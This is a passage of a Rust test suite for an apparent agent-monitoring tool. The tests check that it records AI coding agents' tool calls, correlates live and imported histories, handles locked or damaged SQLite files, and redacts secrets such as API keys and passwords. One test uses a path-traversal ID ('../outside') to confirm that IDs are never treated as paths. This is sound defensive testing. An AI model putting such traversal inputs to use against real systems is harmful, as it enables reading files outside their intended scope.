    for agent in [Agent::Claude, Agent::Codex] {
        connect(&server, home, agent, "live-sizes");
        for (id, response) in [
            ("string", json!("PRIVATE añ")),
            (
                "mcp",
                json!({"content":[{"type":"text","text":"PRIVATE"}],"isError":false}),
            ),
            // Claude Code gives its own tools a result of their own shape.
            (
                "shape",
                json!({"stdout":"PRIVATE","stderr":"","interrupted":false}),
            ),
            ("none", Value::Null),
        ] {
            let event = json!({"hook_event_name":"PostToolUse","session_id":"s","tool_name":"tool",
                "tool_use_id":id,"tool_input":{},"tool_response":response});
            let event = event.to_string();
            run_for_agent(
                &Scope::User,
                Some(home),
                Mode::Observe,
                Some(agent),
                &mut event.as_bytes(),
            );
        }
        let spans = observed_tools(&server);
        assert!(!json!(spans).to_string().contains("PRIVATE"));
        let expected = [
            ("string", Some(10)),
            ("mcp", Some(7)),
            ("shape", None),
            ("none", None),
        ];
        assert_eq!(
            result_sizes(&spans),
            expected.map(|(id, size)| (id.to_owned(), size)).into()
        );
    }
}

/// The IDs that name an observation: the trace, the session and the helper in it.
fn observation_names(spans: &[Value]) -> BTreeSet<(String, String, String)> {
    spans
        .iter()
        .filter(|span| span["name"] == "Tool observation")
        .map(|span| {
            let child = span_text(span, "gentrail.child_session_id").unwrap_or_default();
            (
                span["traceId"].as_str().unwrap().to_owned(),
                span_text(span, "session.id").unwrap().to_owned(),
                child.to_owned(),
            )
        })
        .collect()
}

fn write_agy_conversation(folder: &std::path::Path, conversation: &str, trajectory: &str) {
    fs::create_dir_all(folder).unwrap();
    let db = rusqlite::Connection::open(folder.join(format!("{conversation}.db"))).unwrap();
    db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
    db.execute_batch("CREATE TABLE trajectory_meta (trajectory_id TEXT, cascade_id TEXT);")
        .unwrap();
    db.execute(
        "INSERT INTO trajectory_meta VALUES (?1, ?2)",
        [trajectory, conversation],
    )
    .unwrap();
}

/// Reports the calls of `agy.sql` as Antigravity does after each one.
fn run_agy_hook(home: &std::path::Path, mode: Mode, more: &Value) {
    for (id, tool) in [
        ("synthetic-call-1", "run_command"),
        ("synthetic-call-2", "synthetic_mcp"),
        ("synthetic-call-3", "synthetic_generic"),
    ] {
        let mut event = json!({
            "hookEventName": "PostToolUse", "stepIdx": 2, "result": "PRIVATE", "error": "",
            "toolCall": {"id": id, "name": tool, "args": {}},
        });
        let fields = more.as_object().unwrap().clone();
        event.as_object_mut().unwrap().extend(fields);
        let answer = gentrail_local::hook::agy_for_agent(
            &Scope::User,
            Some(home),
            mode,
            Some(Agent::Agy),
            &mut event.to_string().as_bytes(),
        );
        assert_eq!(answer, json!({}));
    }
}

#[test]
fn a_live_antigravity_call_has_the_ids_of_its_import() {
    let server = MockServer::start("agy-live", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Agy, "agy-live");
    let app = home.join(".gemini/antigravity-cli");
    let folder = app.join("conversations");
    write_agy_conversation(&folder, "conversation-main", "trajectory-main");
    write_agy_conversation(&folder, "conversation-helper", "trajectory-helper");
    let helpers = app.join("brain/conversation-main/.system_generated/subagents");
    fs::create_dir_all(&helpers).unwrap();
    fs::write(
        helpers.join("helper.json"),
        json!({"conversationId": "conversation-helper"}).to_string(),
    )
    .unwrap();

    for conversation in ["conversation-main", "conversation-helper"] {
        let ids =
            json!({"conversationId": conversation, "rootConversationId": "conversation-main"});
        run_agy_hook(home, Mode::Observe, &ids);
    }
    let live = observed_tools(&server);
    import_history_with_options(home, Agent::Agy, &whole_history(), None).unwrap();
    let imported = observed_tools(&server);
    let names = observation_names(&live);
    assert_eq!(names.len(), 6);
    assert_eq!(names, observation_names(&imported));
    assert!(
        names
            .iter()
            .all(|(_, session, _)| session == "trajectory-main")
    );
    // Nothing that an import doesn't send.
    assert!(attribute_keys(&live).is_subset(&attribute_keys(&imported)));

    // The check before a call names the call that the import has.
    let event = json!({
        "hookEventName": "PreToolUse", "conversationId": "conversation-helper",
        "rootConversationId": "conversation-main",
        "toolCall": {"id": "synthetic-call-1", "name": "run_command", "args": {}},
    });
    let answer = gentrail_local::hook::agy_for_agent(
        &Scope::User,
        Some(home),
        Mode::Enforce,
        Some(Agent::Agy),
        &mut event.to_string().as_bytes(),
    );
    assert_eq!(answer, json!({}));
    let check = server.take_otlp().remove(0);
    let target = check_input(&check)["observation_trace_id"].clone();
    assert!(names.iter().any(|(trace, ..)| target == trace.as_str()));
    let spans = otlp_spans(std::slice::from_ref(&check));
    assert_eq!(span_text(&spans[0], "session.id"), Some("trajectory-main"));
}

#[test]
fn an_antigravity_call_is_checked_whatever_its_other_ids_are() {
    let server = MockServer::start("agy-odd", "block");
    let temp = tempfile::tempdir().unwrap();
    connect(&server, temp.path(), Agent::Agy, "agy-odd");
    for field in [
        "rootConversationId",
        "parentConversationId",
        "parentToolCallId",
    ] {
        for odd in [json!(5), json!({}), json!([]), json!(true), Value::Null] {
            let mut event = json!({
                "hookEventName": "PreToolUse", "conversationId": "conversation",
                "toolCall": {"id": "call", "name": "run_command", "args": {}},
            });
            event[field] = odd;
            let answer = gentrail_local::hook::agy_for_agent(
                &Scope::User,
                Some(temp.path()),
                Mode::Enforce,
                Some(Agent::Agy),
                &mut event.to_string().as_bytes(),
            );
            assert_eq!(answer["decision"], "deny", "{event}");
        }
    }
}

#[test]
fn a_live_antigravity_call_keeps_its_id_if_the_history_cannot_answer() {
    let server = MockServer::start("agy-locked", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Agy, "agy-locked");
    let session_of = |conversation: &str| {
        let ids = json!({"conversationId": conversation});
        let started = std::time::Instant::now();
        run_agy_hook(home, Mode::Observe, &ids);
        assert!(started.elapsed() < std::time::Duration::from_secs(6));
        let names = observation_names(&observed_tools(&server));
        let sessions: BTreeSet<_> = names.into_iter().map(|(_, session, _)| session).collect();
        assert_eq!(sessions.len(), 1);
        sessions.into_iter().next().unwrap()
    };
    let folder = home.join(".gemini/antigravity/conversations");
    assert_eq!(session_of("missing"), "missing");
    fs::create_dir_all(&folder).unwrap();
    assert_eq!(session_of("missing"), "missing");
    // An ID is never a path.
    write_agy_conversation(&home.join(".gemini/antigravity"), "outside", "trajectory");
    assert_eq!(session_of("../outside"), "../outside");
    fs::write(folder.join("damaged.db"), "not a database").unwrap();
    assert_eq!(session_of("damaged"), "damaged");

    write_agy_conversation(&folder, "busy", "trajectory-busy");
    let path = folder.join("busy.db");
    let db = rusqlite::Connection::open(&path).unwrap();
    // A write-ahead log that isn't in the file yet.
    db.execute_batch(
        "PRAGMA journal_mode=WAL; UPDATE trajectory_meta SET trajectory_id='trajectory-new';",
    )
    .unwrap();
    assert_eq!(session_of("busy"), "trajectory-new");
    let exclusive = rusqlite::Connection::open(&path).unwrap();
    drop(db);
    exclusive
        .execute_batch("PRAGMA locking_mode=EXCLUSIVE; UPDATE trajectory_meta SET cascade_id='x';")
        .unwrap();
    assert_eq!(session_of("busy"), "busy");
    drop(exclusive);
    // A transaction that is open or was cut off.
    // The ID is there, but only the row that names the conversation counts.
    fs::write(folder.join("busy.db-journal"), [0xd9]).unwrap();
    assert_eq!(session_of("busy"), "busy");
    write_agy_conversation(&folder, "open", "trajectory-open");
    fs::write(folder.join("open.db-journal"), [0xd9]).unwrap();
    assert_eq!(session_of("open"), "trajectory-open");
    fs::remove_file(folder.join("busy.db-journal")).unwrap();
    assert_eq!(session_of("busy"), "trajectory-new");

    // Two copies that don't agree.
    let other = home.join(".gemini/antigravity-cli/conversations");
    write_agy_conversation(&other, "busy", "trajectory-other");
    assert_eq!(session_of("busy"), "busy");
}

#[test]
fn a_live_antigravity_call_fails_if_the_agent_says_so() {
    let server = MockServer::start("agy-failed", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Agy, "agy-failed");
    let failed = |more: Value| -> Vec<bool> {
        let mut event = json!({"conversationId": "failing"});
        let fields = more.as_object().unwrap().clone();
        event.as_object_mut().unwrap().extend(fields);
        run_agy_hook(home, Mode::Observe, &event);
        let spans = observed_tools(&server);
        assert!(!json!(spans).to_string().contains("PRIVATE"));
        spans
            .chunks(2)
            .map(|pair| pair[0]["status"]["code"] == 2)
            .collect()
    };
    assert_eq!(failed(json!({"error": "PRIVATE"})), [true; 3]);
    assert_eq!(failed(json!({"error": " "})), [false; 3]);
    assert_eq!(failed(json!({"error": null})), [false; 3]);
    // Only a command has an exit code.
    let result = |text: &str| failed(json!({"result": text}));
    assert_eq!(
        result("Command exited with code 2.\n\nCommand output:\nPRIVATE"),
        [true, false, false]
    );
    assert_eq!(
        result("Command exited with code 0.\n\nCommand output:\nCommand exited with code 2."),
        [false; 3]
    );
    assert_eq!(result("PRIVATE\nCommand exited with code 2."), [false; 3]);
}

#[test]
fn an_import_reads_a_conversation_again_after_an_open_transaction() {
    let server = MockServer::start("agy-journal", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Agy, "agy-journal");
    let folder = home.join(".gemini/antigravity/conversations");
    fs::create_dir_all(&folder).unwrap();
    let work = temp.path().join("work.db");
    let db = rusqlite::Connection::open(&work).unwrap();
    db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
    db.execute_batch(
        "CREATE TABLE later AS SELECT * FROM steps WHERE idx>2; DELETE FROM steps WHERE idx>2;
         PRAGMA cache_size=2; BEGIN; INSERT INTO steps SELECT * FROM later;
         CREATE TABLE filler AS SELECT zeroblob(90000);",
    )
    .unwrap();
    fs::copy(
        temp.path().join("work.db-journal"),
        folder.join("a.db-journal"),
    )
    .unwrap();
    db.execute_batch("COMMIT").unwrap();
    drop(db);
    // As if the computer stopped after the last write and before the commit.
    fs::copy(&work, folder.join("a.db")).unwrap();
    let options = ImportOptions {
        window_days: None,
        ..ImportOptions::default()
    };
    let import = || import_history_with_options(home, Agent::Agy, &options, None).unwrap();
    assert_eq!(import().tool_calls_found, 1);
    assert_eq!(import().sessions_skipped_resumed, 1);
    // The commit only removes the journal.
    fs::remove_file(folder.join("a.db-journal")).unwrap();
    assert_eq!(import().tool_calls_found, 3);
}

#[test]
fn a_live_call_of_a_codex_subagent_has_the_ids_of_its_import() {
    let server = MockServer::start("codex-live", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Codex, "codex-live");
    let folder = home.join(".codex/sessions/2026/12/28");
    fs::create_dir_all(&folder).unwrap();
    let spawn = json!({"subagent": {"thread_spawn": {"parent_thread_id": "main", "depth": 1}}});
    for (session, source) in [("main", json!("cli")), ("helper", spawn)] {
        let line = |kind: &str, payload: Value| {
            json!({"timestamp": "2026-12-28T10:00:00Z", "type": kind, "payload": payload})
                .to_string()
        };
        let call = json!({"type": "function_call", "name": "shell", "arguments": "{}",
            "call_id": format!("call-{session}")});
        let output = json!({"type": "function_call_output", "output": "ok",
            "call_id": format!("call-{session}")});
        let lines = [
            line("session_meta", json!({"id": session, "source": source})),
            line("response_item", call),
            line("response_item", output),
        ];
        fs::write(
            folder.join(format!("rollout-{session}.jsonl")),
            lines.join("\n") + "\n",
        )
        .unwrap();
    }
    let hook = |event: &str, mode: Mode, call: &str, agent_id: Value| {
        let event = json!({"hook_event_name": event, "session_id": "main", "tool_name": "shell",
            "agent_id": agent_id, "tool_use_id": call, "tool_input": {}, "tool_response": "ok"});
        run_for_agent(
            &Scope::User,
            Some(home),
            mode,
            Some(Agent::Codex),
            &mut event.to_string().as_bytes(),
        );
    };
    hook("PostToolUse", Mode::Observe, "call-main", Value::Null);
    hook("PostToolUse", Mode::Observe, "call-helper", json!("helper"));
    let live = observation_names(&observed_tools(&server));
    import_history_with_options(home, Agent::Codex, &whole_history(), None).unwrap();
    assert_eq!(live.len(), 2);
    assert_eq!(live, observation_names(&observed_tools(&server)));

    // The check before a call names the call that the import has.
    hook("PreToolUse", Mode::Enforce, "call-helper", json!("helper"));
    let target = check_input(&server.take_otlp()[0])["observation_trace_id"].clone();
    assert!(live.iter().any(|(trace, ..)| target == trace.as_str()));
    // An ID that isn't one changes nothing.
    hook("PostToolUse", Mode::Observe, "call-main", json!(7));
    let odd = observation_names(&observed_tools(&server));
    assert!(odd.len() == 1 && odd.is_subset(&live));
}

fn observed_tools(server: &MockServer) -> Vec<Value> {
    let mut spans = Vec::new();
    for batch in server.take_otlp() {
        spans.extend(
            batch["resourceSpans"][0]["scopeSpans"][0]["spans"]
                .as_array()
                .unwrap()
                .iter()
                .filter(|span| {
                    !span["attributes"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .any(|a| a["key"] == "gentrail.usage.record")
                })
                .cloned(),
        );
    }
    spans
}

fn assert_observation(pair: &[Value], id: &str, expected: &str) {
    let (code, output) = match expected {
        "unknown" => (0, "No tool result was recorded."),
        "ok" => (1, "Tool produced a result."),
        "error" => (2, "Tool reported a failure."),
        other => panic!("unexpected status {other}"),
    };
    assert_eq!(pair.len(), 2);
    assert_eq!(pair[0]["traceId"], pair[1]["traceId"]);
    assert_eq!(pair[0]["spanId"], pair[1]["parentSpanId"]);
    assert_eq!(
        attribute(&pair[0], "aigentrail.invocation.status"),
        expected
    );
    for span in pair {
        assert_eq!(attribute(span, "gen_ai.tool.call.id"), id);
        assert_eq!(attribute(span, "output.value"), output);
        assert_eq!(span["status"]["code"], code);
    }
}

#[test]
fn import_retains_resultless_calls_and_correlates_late_results_across_checkpoints() {
    let server = MockServer::start("synthetic-late", "allow");
    let tmp = tempfile::tempdir().unwrap();
    let home = tmp.path();
    let dir = home.join(".omp/agent/sessions");
    let path = dir.join("open.jsonl");
    write_omp_session(&dir, "open.jsonl", "same-session", "echo ok");
    Connection::new(
        Agent::Omp,
        &server.addr,
        "synthetic-late",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let opts = ImportOptions {
        window_days: None,
        ..Default::default()
    };
    let import = || import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(import().tool_calls_found, 1);
    let pending = observed_tools(&server);
    assert_observation(&pending, "same-session-c1", "unknown");
    assert_eq!(import().sessions_skipped_resumed, 1);
    assert!(server.take_otlp().is_empty());

    // An appended result reopens that file without changing any tool identity.
    // Repeated success notifications cannot erase explicit failure evidence.
    let mut file = fs::OpenOptions::new().append(true).open(&path).unwrap();
    for failed in [true, false] {
        writeln!(
            file,
            "{}",
            json!({"type":"message","timestamp":"2026-01-10T00:01:01Z","message":{
            "role":"toolResult","toolCallId":"same-session-c1","isError":failed,
            "content":"PRIVATE_OUTPUT"}})
        )
        .unwrap();
    }
    drop(file);
    assert_eq!(import().tool_calls_found, 1);
    let completed = observed_tools(&server);
    assert_observation(&completed, "same-session-c1", "error");
    for (a, b) in pending.iter().zip(&completed) {
        for key in ["traceId", "spanId", "startTimeUnixNano"] {
            assert_eq!(a[key], b[key]);
        }
        assert!(!b.to_string().contains("PRIVATE_OUTPUT"));
    }
    assert_eq!(import().sessions_skipped_resumed, 1);
    assert!(server.take_otlp().is_empty());
}

#[test]
fn codex_output_objects_and_encoded_results_distinguish_failure_success_and_unknown() {
    let server = MockServer::start("synthetic-outcomes", "allow");
    let tmp = tempfile::tempdir().unwrap();
    let home = tmp.path();
    Connection::new(
        Agent::Codex,
        &server.addr,
        "synthetic-outcomes",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let dir = home.join(".codex/sessions");
    fs::create_dir_all(&dir).unwrap();
    let mut file = fs::File::create(dir.join("results.jsonl")).unwrap();
    let cases = [
        ("error", json!({"isError":true,"text":"PRIVATE_OUTPUT"})),
        ("error", json!({"success":false})),
        (
            "error",
            json!(r#"{"is_error":true,"value":"PRIVATE_OUTPUT"}"#),
        ),
        ("error", json!(r#"{"success":false}"#)),
        ("error", json!({"metadata":{"exit_code":2}})),
        ("ok", json!({"success":true})),
        (
            "ok",
            json!("Process exited with code 0\nOutput:\nProcess exited with code 1"),
        ),
        ("unknown", Value::Null),
    ];
    for (idx, (_, output)) in cases.iter().enumerate() {
        let id = format!("call-{idx}");
        for payload in [
            json!({"type":"function_call","name":"exec_command","call_id":id,"arguments":"{}"}),
            json!({"type":"function_call_output","call_id":id,"output":output}),
        ] {
            writeln!(
                file,
                "{}",
                json!({"timestamp":"2026-01-10T00:01:00Z","type":"response_item","payload":payload})
            )
            .unwrap();
        }
    }
    drop(file);
    let opts = ImportOptions {
        window_days: None,
        ..Default::default()
    };
    let report = import_history_with_options(home, Agent::Codex, &opts, None).unwrap();
    assert_eq!(report.tool_calls_found, cases.len());
    let captured = observed_tools(&server);
    assert_eq!(captured.len(), cases.len() * 2);
    for (idx, (expected, _)) in cases.iter().enumerate() {
        assert_observation(
            &captured[2 * idx..2 * idx + 2],
            &format!("call-{idx}"),
            expected,
        );
    }
    assert!(
        !serde_json::to_string(&captured)
            .unwrap()
            .contains("PRIVATE_OUTPUT")
    );
}

#[cfg(unix)]
#[test]
fn live_and_historical_arguments_share_the_same_privacy_boundary() {
    for agent in [Agent::Omp, Agent::Codex] {
        let server = MockServer::start("synthetic-redaction", "allow");
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path();
        Connection::new(
            agent,
            &server.addr,
            "synthetic-redaction",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap()
        .save(home)
        .unwrap();
        let mut args = json!({"command":"echo ok","cmd":["git","status"],"query":"SELECT 1"});
        for key in [
            "newString",
            "oldString",
            "new_string",
            "OLD_STRING",
            "new.Text",
            "old-text",
            "newSource",
            "new_source",
            "systemPrompt",
            "system_prompt",
            "SYSTEM-PROMPT",
            "system.prompt",
            "System Prompt",
            "valueText",
            "newContent",
            "fileContents",
            "systemInstructions",
            "inputText",
            "apiKey",
            "password",
            "api.token",
        ] {
            args[key] = json!("PRIVATE_ARGUMENT");
        }
        if agent == Agent::Codex {
            for key in [
                "rawInput",
                "file_path",
                "script",
                "arbitraryMcpField",
                "PromptFile",
                "CMD",
            ] {
                args[key] = json!("PRIVATE_ARGUMENT");
            }
        }
        for stage in ["PreToolUse", "PostToolUse"] {
            let event = json!({"hook_event_name":stage,"session_id":"s","tool_name":"bash",
                "tool_use_id":"id","tool_input":args,"tool_response":{"success":true,"text":"PRIVATE_OUTPUT"}}).to_string();
            let _ = run_for_agent(
                &Scope::User,
                Some(home),
                Mode::Enforce,
                Some(agent),
                &mut event.as_bytes(),
            );
        }
        let expected = json!({"command":"echo ok","cmd":"git status","query":"SELECT 1"});
        let decisions = server.decisions.lock().unwrap().clone();
        assert_eq!(decisions.len(), 1);
        assert_eq!(decisions[0]["tool_args"], expected);
        assert!(
            !serde_json::to_string(&decisions)
                .unwrap()
                .contains("PRIVATE_")
        );
        let posts = server.take_otlp();
        assert_eq!(posts.len(), 2);
        assert_eq!(check_input(&posts[0])["arguments"], expected);
        let live_tool = &posts[1]["resourceSpans"][0]["scopeSpans"][0]["spans"][1];
        let input = |span: &Value| {
            serde_json::from_str::<Value>(attribute(span, "input.value").as_str().unwrap()).unwrap()
        };
        assert_eq!(input(live_tool), expected);
        assert!(!serde_json::to_string(&posts).unwrap().contains("PRIVATE_"));

        let timestamp = "2026-01-10T00:01:00Z";
        let (path, record) = if agent == Agent::Codex {
            (
                ".codex/sessions",
                json!({"type":"response_item","timestamp":timestamp,
              "payload":{"type":"function_call","name":"bash","call_id":"id","arguments":args.to_string()}}),
            )
        } else {
            (
                ".omp/agent/sessions",
                json!({"type":"message","timestamp":timestamp,"message":{
                "role":"assistant","content":[{"type":"toolCall","name":"bash","id":"id","arguments":args}]}}),
            )
        };
        fs::create_dir_all(home.join(path)).unwrap();
        fs::write(home.join(path).join("s.jsonl"), record.to_string()).unwrap();
        let opts = ImportOptions {
            window_days: None,
            ..Default::default()
        };
        import_history_with_options(home, agent, &opts, None).unwrap();
        let spans = observed_tools(&server);
        assert_eq!(spans.len(), 2);
        assert_eq!(input(&spans[1]), expected);
        assert_eq!(spans[1]["traceId"], live_tool["traceId"]);
        assert!(!serde_json::to_string(&spans).unwrap().contains("PRIVATE_"));
    }
}

#[cfg(unix)]
#[test]
fn cli_reports_partial_receipts_before_exiting_nonzero_and_keeps_legacy_compatibility() {
    let server = MockServer::start("synthetic-partial", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    write_omp_session(
        &home.join(".omp/agent/sessions"),
        "partial.jsonl",
        "partial",
        "echo safe",
    );
    Connection::new(
        Agent::Omp,
        &server.addr,
        "synthetic-partial",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(&home)
    .unwrap();
    let run = |args: &[&str]| {
        isolated_command(support::gentrail_bin(), &home)
            .args(args)
            .args(["--agent", "omp", "--all", "--home"])
            .arg(&home)
            .output()
            .unwrap()
    };
    let rejected = r#"{"partialSuccess":{"rejectedSpans":"1"}}"#;
    for args in [
        &["history-import", "--json"][..],
        &["history-import"],
        &["saas", "sync"],
    ] {
        server.queue_trace_response("200 OK", &[("Gentrail-Accepted-Spans", "2")], rejected);
        let partial = run(args);
        assert_eq!(partial.status.code(), Some(2), "{partial:?}");
        if args.contains(&"--json") {
            let json: Value = serde_json::from_slice(&partial.stdout).unwrap();
            assert_eq!(json["spans_submitted"], 3);
            assert_eq!(json["spans_accepted"], 2);
            assert_eq!(json["spans_rejected"], 1);
        } else {
            assert!(
                String::from_utf8_lossy(&partial.stdout)
                    .contains("3 submitted, 2 accepted, 1 rejected")
            );
        }

        // A legacy OTLP server can identify a rejection even when it cannot
        // confirm writes for the remaining spans.
        server.queue_trace_response("200 OK", &[], rejected);
        let missing = run(args);
        assert_eq!(missing.status.code(), Some(2), "{missing:?}");
        let output = String::from_utf8_lossy(&missing.stdout);
        if args.contains(&"--json") {
            let json: Value = serde_json::from_str(&output).unwrap();
            assert_eq!(json["spans_rejected"], 1);
            assert_eq!(json["spans_unverified"], 2);
        } else {
            assert!(output.contains("1 rejected, 2 unverified"));
        }

        server.queue_trace_response("200 OK", &[], "{}");
        let legacy = run(args);
        assert!(legacy.status.success(), "{legacy:?}");
        if args.contains(&"--json") {
            let json: Value = serde_json::from_slice(&legacy.stdout).unwrap();
            assert_eq!(json["spans_unverified"], 3);
        } else {
            assert!(String::from_utf8_lossy(&legacy.stdout).contains("3 unverified"));
        }
    }
    let clean = run(&["history-import"]);
    assert!(clean.status.success(), "{clean:?}");
    assert!(String::from_utf8_lossy(&clean.stdout).contains("3 submitted, 3 accepted, 0 rejected"));
    let resumed = run(&["saas", "sync"]);
    assert!(resumed.status.success(), "{resumed:?}");
    assert!(
        String::from_utf8_lossy(&resumed.stdout).contains("1 sessions resumed"),
        "{resumed:?}"
    );
}

#[cfg(unix)]
#[test]
fn interrupted_json_reports_only_confirmed_work_and_resumes_the_rest() {
    let server = MockServer::start("temporary-credential", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    for name in ["one", "two"] {
        write_omp_session(
            &home.join(".omp/agent/sessions"),
            &format!("{name}.jsonl"),
            name,
            "echo safe",
        );
    }
    Connection::new(
        Agent::Omp,
        &server.addr,
        "temporary-credential",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(&home)
    .unwrap();
    let run = || {
        isolated_command(support::gentrail_bin(), &home)
            .args([
                "history-import",
                "--json",
                "--all",
                "--agent",
                "omp",
                "--concurrency",
                "1",
                "--batch-size",
                "3",
                "--home",
            ])
            .arg(&home)
            .output()
            .unwrap()
    };
    let accepted = &[("Gentrail-Accepted-Spans", "3")];
    server.queue_trace_response("200 OK", accepted, "{}");
    server.queue_trace_response(
        "400 Bad Request",
        &[],
        r#"{"error":"PRIVATE_SERVER_MESSAGE"}"#,
    );
    let first = run();
    assert_eq!(first.status.code(), Some(2));
    let receipt: Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(receipt["status"], "interrupted");
    assert_eq!(receipt["spans_accepted"], 3);
    assert_eq!(receipt["sessions_completed"], 1);
    assert_eq!(receipt["batches_completed"], 1);
    assert!(receipt.get("spans_created").is_none());
    let error = String::from_utf8_lossy(&first.stderr);
    assert!(error.contains("400") && error.contains("resume"), "{error}");
    for value in ["temporary-credential", "PRIVATE_SERVER_MESSAGE"] {
        assert!(!error.contains(value) && !receipt.to_string().contains(value));
    }
    server.queue_trace_response("200 OK", accepted, "{}");
    let second = run();
    assert!(second.status.success());
    let receipt: Value = serde_json::from_slice(&second.stdout).unwrap();
    assert_eq!(receipt["sessions_skipped_resumed"], 1);
    assert_eq!(receipt["spans_accepted"], 3);
    assert!(receipt.get("status").is_none());
}

#[test]
fn history_import_supports_agy_sqlite_wal_codex_jsonl_and_all_agents() {
    use gentrail_local::saas::{
        discover_local_session_counts, import_all_history_with_options, zero_session_hint,
    };

    let server = MockServer::start("multi-harness-key", "allow");
    let home = tempfile::tempdir().unwrap();

    // 1. Native Antigravity SQLite conversation DB (WAL mode + trajectory_meta + gen_metadata + steps).
    let agy_dir = home.path().join(".gemini/antigravity-cli/conversations");
    fs::create_dir_all(&agy_dir).unwrap();
    let db_path = agy_dir.join("conv-wal.db");
    {
        let db = rusqlite::Connection::open(&db_path).unwrap();
        db.execute_batch("PRAGMA journal_mode=WAL; PRAGMA wal_autocheckpoint=0;")
            .unwrap();
        db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
        db.execute_batch(
            "CREATE TABLE trajectory_meta (trajectory_id TEXT PRIMARY KEY);
             INSERT INTO trajectory_meta VALUES ('agy-traj-42');
             CREATE TABLE gen_metadata (idx INTEGER PRIMARY KEY, data BLOB);",
        )
        .unwrap();
        // Minimal hand-encoded protobuf for GenMetadataRow:
        // field 4 (generation_id) = "gen-1"
        // field 1 (response): field 19 (model) = "gemini-2.5-pro", field 4 (usage): f2=1200, f3=300, f5=5000
        let mut usage = Vec::new();
        usage.extend_from_slice(&[0x10, 0xb0, 0x09]); // f2 = 1200
        usage.extend_from_slice(&[0x18, 0xac, 0x02]); // f3 = 300
        usage.extend_from_slice(&[0x28, 0x88, 0x27]); // f5 = 5000
        let mut resp = Vec::new();
        resp.push(0x22); // f4 len-delimited
        resp.push(usage.len() as u8);
        resp.extend_from_slice(&usage);
        let model = b"gemini-2.5-pro";
        resp.extend_from_slice(&[0x9a, 0x01, model.len() as u8]); // f19 string
        resp.extend_from_slice(model);
        let mut row = Vec::new();
        row.push(0x0a); // f1 len-delimited
        row.push(resp.len() as u8);
        row.extend_from_slice(&resp);
        let gen_id = b"gen-1";
        row.extend_from_slice(&[0x22, gen_id.len() as u8]); // f4 string
        row.extend_from_slice(gen_id);
        db.execute("INSERT INTO gen_metadata VALUES (0, ?1)", [row])
            .unwrap();
    }

    // 2. Codex JSONL session (session_meta, turn_context, function_call, function_call_output exit 2, token_count).
    let codex_dir = home.path().join(".codex/sessions/2026/05/01");
    fs::create_dir_all(&codex_dir).unwrap();
    let codex_jsonl = [
        json!({"timestamp":"2026-05-01T00:00:00Z","type":"session_meta","payload":{"id":"codex-sess-7"}}).to_string(),
        json!({"timestamp":"2026-05-01T00:00:01Z","type":"turn_context","payload":{"model":"gpt-5.4"}}).to_string(),
        json!({"timestamp":"2026-05-01T00:00:02Z","type":"response_item","payload":{"type":"function_call","call_id":"cx-1","name":"exec_command","arguments":"{\"cmd\":\"echo /home/alice/secret user@example.com\"}"}}).to_string(),
        json!({"timestamp":"2026-05-01T00:00:03Z","type":"response_item","payload":{"type":"function_call_output","call_id":"cx-1","output":"Process exited with code 2\nfailed"}}).to_string(),
        json!({"timestamp":"2026-05-01T00:00:04Z","type":"event_msg","payload":{"type":"token_count","info":{"last_token_usage":{"input_tokens":2000,"cached_input_tokens":800,"output_tokens":400},"total_token_usage":{"total_tokens":2400}}}}).to_string(),
        // Duplicate token_count with same total_tokens must not double-count.
        json!({"timestamp":"2026-05-01T00:00:05Z","type":"event_msg","payload":{"type":"token_count","info":{"last_token_usage":{"input_tokens":2000,"cached_input_tokens":800,"output_tokens":400},"total_token_usage":{"total_tokens":2400}}}}).to_string(),
    ]
    .join("\n");
    fs::write(codex_dir.join("rollout-1.jsonl"), codex_jsonl + "\n").unwrap();

    // Discovery and zero-session hint detect both codex and agy when querying omp.
    let counts = discover_local_session_counts(home.path(), None);
    assert!(counts.contains(&(Agent::Codex, 1)));
    assert!(counts.contains(&(Agent::Agy, 1)));
    let hint = zero_session_hint(home.path(), Agent::Omp, None).unwrap();
    assert!(hint.contains("codex (1)"));
    assert!(hint.contains("agy (1)"));

    // Dry run across --agent all previews both codex and agy.
    let dry_all = import_all_history_with_options(
        home.path(),
        &ImportOptions {
            dry_run: true,
            window_days: None,
            ..ImportOptions::default()
        },
        None,
    )
    .unwrap();
    assert_eq!(dry_all.reports.len(), 2);
    assert_eq!(dry_all.sessions_found(), 2);
    assert_eq!(dry_all.tool_calls_found(), 4); // 3 from agy.sql + 1 from codex
    assert_eq!(dry_all.usage_records_found(), 2); // 1 from agy gen_metadata + 1 deduped from codex

    // Connect only agy -> --agent all uploads agy and reports codex as skipped_unconnected.
    let agy_conn = Connection::new(
        Agent::Agy,
        &server.addr,
        "multi-harness-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap();
    agy_conn.save(home.path()).unwrap();

    let live_opts = ImportOptions {
        dry_run: false,
        window_days: None,
        retry_base_ms: 0,
        ..ImportOptions::default()
    };
    let live_agy_only = import_all_history_with_options(home.path(), &live_opts, None).unwrap();
    assert_eq!(live_agy_only.reports.len(), 1);
    assert_eq!(live_agy_only.reports[0].agent, "agy");
    assert_eq!(live_agy_only.reports[0].tool_calls_found, 3);
    assert_eq!(live_agy_only.reports[0].usage_records_found, 1);
    assert_eq!(live_agy_only.reports[0].spans_accepted, 7); // 3*2 tool spans + 1 usage span
    assert_eq!(
